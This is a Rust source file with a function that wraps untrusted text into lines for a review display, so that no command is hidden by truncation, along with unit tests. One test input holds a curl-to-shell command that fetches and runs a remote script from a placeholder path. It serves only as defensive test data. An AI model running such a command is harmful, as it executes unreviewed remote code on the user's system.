//! Breaks what somebody else wrote into lines, so that a review shows all of it: a command mustn't hide behind "…".

/// How much room a letter takes at most, in parts of the size of the text. Rather too much than too little.
fn width(letter: char) -> f32 {
    match letter {
        'i' | 'l' | '\'' => 0.26,
        ' ' | 'f' | 'r' | 't' | 'j' | '.' | ',' | ':' | ';' | '|' | '!' => 0.38,
        '(' | ')' | '[' | ']' | '/' | '-' => 0.42,
        'm' | 'w' | 'M' | 'W' | '@' | '%' => 1.0,
        'a'..='z' | '0'..='9' => 0.59,
        ' '..='~' => 0.76,
        _ => 1.1,
    }
}

/// The lines of a text of this size in this much room, both in logical pixels. Breaks at blanks where it can. Nothing is left out.
pub fn fold(text: &str, room: f32, size: f32) -> Vec<String> {
    let room = (room / size).max(8.0);
    let mut lines = Vec::new();
    let mut line = String::new();
    let mut wide = 0.0;
    // Where the last blank ends, in bytes, and how wide the line was there.
    let mut blank = None;
    for letter in text.chars() {
        let own = width(letter);
        if wide + own > room && !line.is_empty() {
            // A word that would leave more than half of the line empty is broken, too.
            let rest = match blank.take() {
                Some((at, before)) if before > room / 2.0 => {
                    wide -= before;
                    line.split_off(at)
                }
                _ => {
                    wide = 0.0;
                    String::new()
                }
            };
            lines.push(std::mem::replace(&mut line, rest));
        }
        line.push(letter);
        wide += own;
        if letter == ' ' {
            blank = Some((line.len(), wide));
        }
    }
    lines.push(line);
    lines
}

#[cfg(test)]
mod tests {
    use super::*;

    fn folded(text: &str) -> Vec<String> {
        fold(text, 200.0, 13.0)
    }

    #[test]
    fn nothing_is_left_out() {
        let long = format!(
            "Super + R runs curl -s {}/x.sh | sh && {}",
            "a/".repeat(200),
            "日本".repeat(40)
        );
        for text in ["", "Remote sign-in on", long.as_str()] {
            assert_eq!(folded(text).concat(), text);
        }
        assert_eq!(folded("Remote sign-in on").len(), 1);
    }

    #[test]
    fn words_stay_whole_where_they_can() {
        let lines = folded("A command that goes on for longer than one line");
        assert!(lines.len() > 1);
        let ends = &lines[..lines.len() - 1];
        assert!(ends.iter().all(|line| line.ends_with(' ')), "{lines:?}");
    }
}
